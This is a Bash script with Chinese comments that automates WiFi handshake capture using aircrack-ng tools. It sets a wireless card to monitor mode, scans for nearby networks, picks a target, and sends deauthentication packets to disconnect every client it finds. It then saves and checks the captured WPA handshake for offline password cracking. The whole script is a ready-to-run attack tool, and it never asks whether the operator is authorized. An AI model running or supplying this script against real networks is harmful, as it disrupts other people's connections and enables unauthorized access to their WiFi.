#!/bin/bash

# WiFi 握手包自动抓取脚本
# 需要 root 权限运行

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

INTERFACE=""
MON_INTERFACE=""
TARGET_BSSID=""
TARGET_CHANNEL=""
TARGET_ESSID=""
OUTPUT_DIR="./captures"
CAPTURE_FILE=""
DEAUTH_COUNT=5
TIMEOUT=120
CLEANUP_DONE=false

cleanup() {
    # 防止重复执行
    [ "$CLEANUP_DONE" = true ] && return
    CLEANUP_DONE=true
    
    echo -e "\n${YELLOW}[*] 清理中...${NC}"
    pkill -9 airodump-ng 2>/dev/null
    pkill -9 aireplay-ng 2>/dev/null
    if [ -n "$MON_INTERFACE" ] && iw dev 2>/dev/null | grep -q "$MON_INTERFACE"; then
        airmon-ng stop "$MON_INTERFACE" &>/dev/null
    fi
    tput cnorm 2>/dev/null
    echo -e "${YELLOW}[*] 恢复 NetworkManager...${NC}"
    sudo systemctl start NetworkManager 2>/dev/null
    echo -e "${GREEN}[+] 清理完成${NC}"
    exit 0
}

trap cleanup EXIT INT TERM

check_root() {
    if [ "$EUID" -ne 0 ]; then
        echo -e "${RED}[!] 请使用 root 权限运行此脚本${NC}"
        exit 1
    fi
}

check_dependencies() {
    local deps=("airmon-ng" "airodump-ng" "aireplay-ng" "aircrack-ng")
    local need_install=false
    
    for dep in "${deps[@]}"; do
        if ! command -v "$dep" &>/dev/null; then
            need_install=true
            break
        fi
    done
    
    if [ "$need_install" = true ]; then
        echo -e "${YELLOW}[*] 检测到缺少 aircrack-ng，正在自动安装...${NC}"
        
        if command -v dnf &>/dev/null; then
            dnf install -y aircrack-ng
        elif command -v apt &>/dev/null; then
            apt update && apt install -y aircrack-ng
        elif command -v pacman &>/dev/null; then
            pacman -Sy --noconfirm aircrack-ng
        elif command -v zypper &>/dev/null; then
            zypper install -y aircrack-ng
        else
            echo -e "${RED}[!] 无法识别包管理器，请手动安装 aircrack-ng${NC}"
            exit 1
        fi
        
        echo -e "${GREEN}[+] aircrack-ng 安装完成${NC}"
    fi
}

select_interface() {
    echo -e "${GREEN}[+] 检测无线网卡...${NC}"
    local interfaces=($(iw dev | grep Interface | awk '{print $2}'))
    
    if [ ${#interfaces[@]} -eq 0 ]; then
        echo -e "${RED}[!] 未找到无线网卡${NC}"
        exit 1
    fi
    
    if [ ${#interfaces[@]} -eq 1 ]; then
        INTERFACE="${interfaces[0]}"
        echo -e "${GREEN}[+] 自动选择唯一网卡: $INTERFACE${NC}"
    else
        echo -e "${GREEN}[+] 可用的无线网卡:${NC}"
        for i in "${!interfaces[@]}"; do
            echo "  [$i] ${interfaces[$i]}"
        done
        read -p "选择网卡编号: " choice
        INTERFACE="${interfaces[$choice]}"
        echo -e "${GREEN}[+] 已选择: $INTERFACE${NC}"
    fi
}

start_monitor_mode() {
    echo -e "${YELLOW}[*] 启动监听模式...${NC}"
    airmon-ng check kill &>/dev/null
    airmon-ng start "$INTERFACE" &>/dev/null
    MON_INTERFACE="${INTERFACE}mon"
    
    if ! iw dev | grep -q "$MON_INTERFACE"; then
        MON_INTERFACE="$INTERFACE"
    fi
    
    echo -e "${GREEN}[+] 监听模式已启动: $MON_INTERFACE${NC}"
}

scan_networks() {
    local scan_file="/tmp/wifi_scan"
    
    rm -f ${scan_file}* /tmp/stop_scan 2>/dev/null
    
    echo -e "${YELLOW}[*] 启动实时扫描，按 Ctrl+C 停止扫描并选择目标...${NC}"
    sleep 2
    
    # 后台运行 airodump-ng
    airodump-ng "$MON_INTERFACE" -w "$scan_file" --output-format csv &>/dev/null &
    local scan_pid=$!
    
    # 隐藏光标
    tput civis 2>/dev/null
    
    local scan_stopped=false
    
    # 临时 trap 用于停止扫描
    trap "scan_stopped=true" INT
    
    # 定时刷新显示
    while [ "$scan_stopped" = false ]; do
        # 获取终端行数
        local term_lines=$(tput lines 2>/dev/null || echo 24)
        local max_display=$((term_lines - 3))
        [ $max_display -lt 5 ] && max_display=5
        
        # 清屏并打印表头
        clear
        printf "%-4s %-6s %-4s %-10s %-18s %-30s\n" "ID" "PWR" "CH" "加密" "BSSID" "ESSID"
        echo "--------------------------------------------------------------------------------"
        
        local idx=1
        local output=""
        
        if [ -f "${scan_file}-01.csv" ]; then
            output=$(awk -F',' '
            /Station MAC/ { exit }
            NR > 2 {
                bssid=$1; gsub(/^[ \t]+|[ \t]+$/, "", bssid)
                channel=$4; gsub(/^[ \t]+|[ \t]+$/, "", channel)
                privacy=$6; gsub(/^[ \t]+|[ \t]+$/, "", privacy)
                power=$9; gsub(/^[ \t]+|[ \t]+$/, "", power)
                essid=$14; gsub(/^[ \t]+|[ \t]+$/, "", essid)
                
                if (bssid ~ /^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$/ && channel ~ /^[0-9]+$/) {
                    if (essid == "") essid = "<隐藏>"
                    pwr = power + 0
                    printf "%d|%s|%s|%s|%s|%s\n", pwr, essid, bssid, channel, power, privacy
                }
            }' "${scan_file}-01.csv" 2>/dev/null | sort -t'|' -k1 -rn | head -$max_display)
            
            while IFS='|' read -r pwr essid bssid channel power privacy; do
                [ -z "$bssid" ] && continue
                printf "%-4s %-6s %-4s %-10s %-18s %-30s\n" "[$idx]" "$power" "$channel" "$privacy" "$bssid" "${essid:0:28}"
                idx=$((idx + 1))
            done <<< "$output"
        fi
        
        echo "--------------------------------------------------------------------------------"
        printf "按 Ctrl+C 停止扫描...\n"
        
        sleep 1
    done
    
    # 恢复 trap
    trap cleanup EXIT INT TERM
    
    # 显示光标
    tput cnorm 2>/dev/null
    
    # 停止 airodump
    kill $scan_pid 2>/dev/null
    wait $scan_pid 2>/dev/null
    
    # 清屏后显示最终结果
    clear
    
    # 构建网络列表
    declare -gA NETWORKS
    local idx=1
    
    echo -e "${GREEN}[+] 扫描结果:${NC}"
    printf "%-4s %-6s %-4s %-10s %-18s %-30s\n" "ID" "PWR" "CH" "加密" "BSSID" "ESSID"
    echo "--------------------------------------------------------------------------------"
    
    local final_output=$(awk -F',' '
    /Station MAC/ { exit }
    NR > 2 {
        bssid=$1; gsub(/^[ \t]+|[ \t]+$/, "", bssid)
        channel=$4; gsub(/^[ \t]+|[ \t]+$/, "", channel)
        privacy=$6; gsub(/^[ \t]+|[ \t]+$/, "", privacy)
        power=$9; gsub(/^[ \t]+|[ \t]+$/, "", power)
        essid=$14; gsub(/^[ \t]+|[ \t]+$/, "", essid)
        
        if (bssid ~ /^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$/ && channel ~ /^[0-9]+$/) {
            if (essid == "") essid = "<隐藏>"
            pwr = power + 0
            printf "%d|%s|%s|%s|%s|%s\n", pwr, essid, bssid, channel, power, privacy
        }
    }' "${scan_file}-01.csv" 2>/dev/null | sort -t'|' -k1 -rn)
    
    while IFS='|' read -r pwr essid bssid channel power privacy; do
        [ -z "$bssid" ] && continue
        printf "%-4s %-6s %-4s %-10s %-18s %-30s\n" "[$idx]" "$power" "$channel" "$privacy" "$bssid" "${essid:0:28}"
        NETWORKS[$idx]="$bssid|$channel|$essid"
        idx=$((idx + 1))
    done <<< "$final_output"
    
    echo "--------------------------------------------------------------------------------"
    
    if [ $idx -eq 1 ]; then
        echo -e "${RED}[!] 未发现网络${NC}"
        rm -f ${scan_file}* 2>/dev/null
        exit 1
    fi
    
    echo ""
    echo -e "${YELLOW}输入编号选择网络，或直接输入 BSSID (如 AA:BB:CC:DD:EE:FF)${NC}"
    read -p "选择: " net_choice
    
    if [[ "$net_choice" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
        TARGET_BSSID="$net_choice"
        local found=false
        for key in "${!NETWORKS[@]}"; do
            IFS='|' read -r b c e <<< "${NETWORKS[$key]}"
            if [ "$b" = "$TARGET_BSSID" ]; then
                TARGET_CHANNEL="$c"
                TARGET_ESSID="$e"
                found=true
                break
            fi
        done
        if [ "$found" = false ]; then
            read -p "输入信道: " TARGET_CHANNEL
            TARGET_ESSID="unknown"
        fi
    else
        IFS='|' read -r TARGET_BSSID TARGET_CHANNEL TARGET_ESSID <<< "${NETWORKS[$net_choice]}"
    fi
    
    rm -f ${scan_file}* 2>/dev/null
    [ -z "$TARGET_ESSID" ] && TARGET_ESSID="hidden"
    echo -e "${GREEN}[+] 目标: $TARGET_ESSID ($TARGET_BSSID) 信道: $TARGET_CHANNEL${NC}"
}


capture_handshake() {
    mkdir -p "$OUTPUT_DIR"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    CAPTURE_FILE="${OUTPUT_DIR}/${TARGET_ESSID}_${timestamp}"
    
    echo -e "${YELLOW}[*] 开始抓包: $CAPTURE_FILE${NC}"
    
    airodump-ng "$MON_INTERFACE" \
        --bssid "$TARGET_BSSID" \
        -c "$TARGET_CHANNEL" \
        -w "$CAPTURE_FILE" \
        --output-format pcap,csv &>/dev/null &
    local dump_pid=$!
    
    # 先等待一段时间检测客户端
    local wait_client=0
    local max_wait_client=120
    local clients_found=false
    
    while [ $wait_client -lt $max_wait_client ]; do
        sleep 2
        wait_client=$((wait_client + 2))
        
        local csv_file="${CAPTURE_FILE}-01.csv"
        if [ -f "$csv_file" ]; then
            local client_count=$(awk -F',' -v bssid="$TARGET_BSSID" '
                /Station MAC/ { found=1; next }
                found && $6 ~ bssid { count++ }
                END { print count+0 }
            ' "$csv_file" 2>/dev/null)
            
            if [ "$client_count" -gt 0 ]; then
                clients_found=true
                printf "\r%-60s\n" "[+] 发现 $client_count 个客户端"
                break
            fi
        fi
        
        printf "\r${YELLOW}[*] 等待客户端... (%d/%d 秒)${NC}" "$wait_client" "$max_wait_client"
    done
    
    if [ "$clients_found" = false ]; then
        echo ""
        echo -e "${RED}[!] 未发现连接到该 WiFi 的客户端${NC}"
        kill $dump_pid 2>/dev/null
        wait $dump_pid 2>/dev/null
        rm -f ${CAPTURE_FILE}* 2>/dev/null
        echo -e "${YELLOW}[*] 返回网络列表重新选择...${NC}"
        sleep 2
        return 2
    fi
    
    local start_time=$(date +%s)
    local sent_clients=""
    local capture_stopped=false
    
    # 临时 trap 用于返回扫描
    trap "capture_stopped=true" INT
    
    while [ "$capture_stopped" = false ]; do
        local current_time=$(date +%s)
        local elapsed=$((current_time - start_time))
        
        if [ $elapsed -ge $TIMEOUT ]; then
            echo -e "${RED}[!] 超时，未捕获到握手包${NC}"
            trap cleanup EXIT INT TERM
            kill $dump_pid 2>/dev/null
            return 1
        fi
        
        # 检查是否已捕获握手包
        if [ -f "${CAPTURE_FILE}-01.cap" ]; then
            if aircrack-ng "${CAPTURE_FILE}-01.cap" 2>/dev/null | grep -q "1 handshake"; then
                echo -e "${GREEN}[+] 成功捕获握手包!${NC}"
                trap cleanup EXIT INT TERM
                kill $dump_pid 2>/dev/null
                return 0
            fi
        fi
        
        local csv_file="${CAPTURE_FILE}-01.csv"
        if [ -f "$csv_file" ]; then
            while IFS=',' read -r client_mac _ _ _ _ assoc_bssid _; do
                client_mac=$(echo "$client_mac" | xargs 2>/dev/null)
                assoc_bssid=$(echo "$assoc_bssid" | xargs 2>/dev/null)
                
                if [[ "$client_mac" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]] && [ "$assoc_bssid" = "$TARGET_BSSID" ]; then
                    if ! echo "$sent_clients" | grep -q "$client_mac"; then
                        echo -e "${GREEN}[+] 发现客户端: $client_mac${NC}"
                        echo -e "${YELLOW}[*] 发送断开认证包... (Ctrl+C 返回扫描)${NC}"
                        
                        # 锁定信道
                        iw dev "$MON_INTERFACE" set channel "$TARGET_CHANNEL" 2>/dev/null
                        
                        # 发送 deauth
                        aireplay-ng -0 $DEAUTH_COUNT \
                            -a "$TARGET_BSSID" \
                            -c "$client_mac" \
                            --ignore-negative-one \
                            "$MON_INTERFACE" &>/dev/null
                        
                        sent_clients="$sent_clients $client_mac"
                        
                        if [ -f "${CAPTURE_FILE}-01.cap" ]; then
                            if aircrack-ng "${CAPTURE_FILE}-01.cap" 2>/dev/null | grep -q "1 handshake"; then
                                echo -e "${GREEN}[+] 成功捕获握手包!${NC}"
                                trap cleanup EXIT INT TERM
                                kill $dump_pid 2>/dev/null
                                return 0
                            fi
                        fi
                    fi
                fi
            done < <(awk '/Station MAC/,0' "$csv_file" 2>/dev/null | tail -n +2)
        fi
        
        sleep 2
    done
    
    # 用户按了 Ctrl+C，返回扫描
    trap cleanup EXIT INT TERM
    echo -e "\n${YELLOW}[*] 返回网络列表...${NC}"
    kill $dump_pid 2>/dev/null
    wait $dump_pid 2>/dev/null
    rm -f ${CAPTURE_FILE}* 2>/dev/null
    sleep 1
    return 2
}

verify_capture() {
    local cap_file="${CAPTURE_FILE}-01.cap"
    
    if [ -f "$cap_file" ]; then
        echo -e "${GREEN}[+] 验证握手包...${NC}"
        local result=$(aircrack-ng "$cap_file" 2>/dev/null)
        
        if echo "$result" | grep -q "1 handshake"; then
            echo -e "${GREEN}[+] 握手包验证成功!${NC}"
            echo -e "${GREEN}[+] 文件保存在: $cap_file${NC}"
            
            local final_name="${OUTPUT_DIR}/${TARGET_ESSID}_handshake.cap"
            cp "$cap_file" "$final_name"
            echo -e "${GREEN}[+] 已复制到: $final_name${NC}"
            return 0
        fi
    fi
    
    echo -e "${RED}[!] 未能验证握手包${NC}"
    return 1
}

main() {
    echo -e "${GREEN}"
    echo "=================================="
    echo "  WiFi 握手包自动抓取工具"
    echo "=================================="
    echo -e "${NC}"
    
    check_root
    check_dependencies
    select_interface
    start_monitor_mode
    
    while true; do
        scan_networks
        
        local result=0
        capture_handshake || result=$?
        
        if [ $result -eq 0 ]; then
            verify_capture
            break
        elif [ $result -eq 2 ]; then
            # 没有客户端，返回重新选择
            continue
        else
            # 超时或其他错误
            break
        fi
    done
    
    echo -e "${GREEN}[+] 完成${NC}"
    exit 0
}

main "$@"
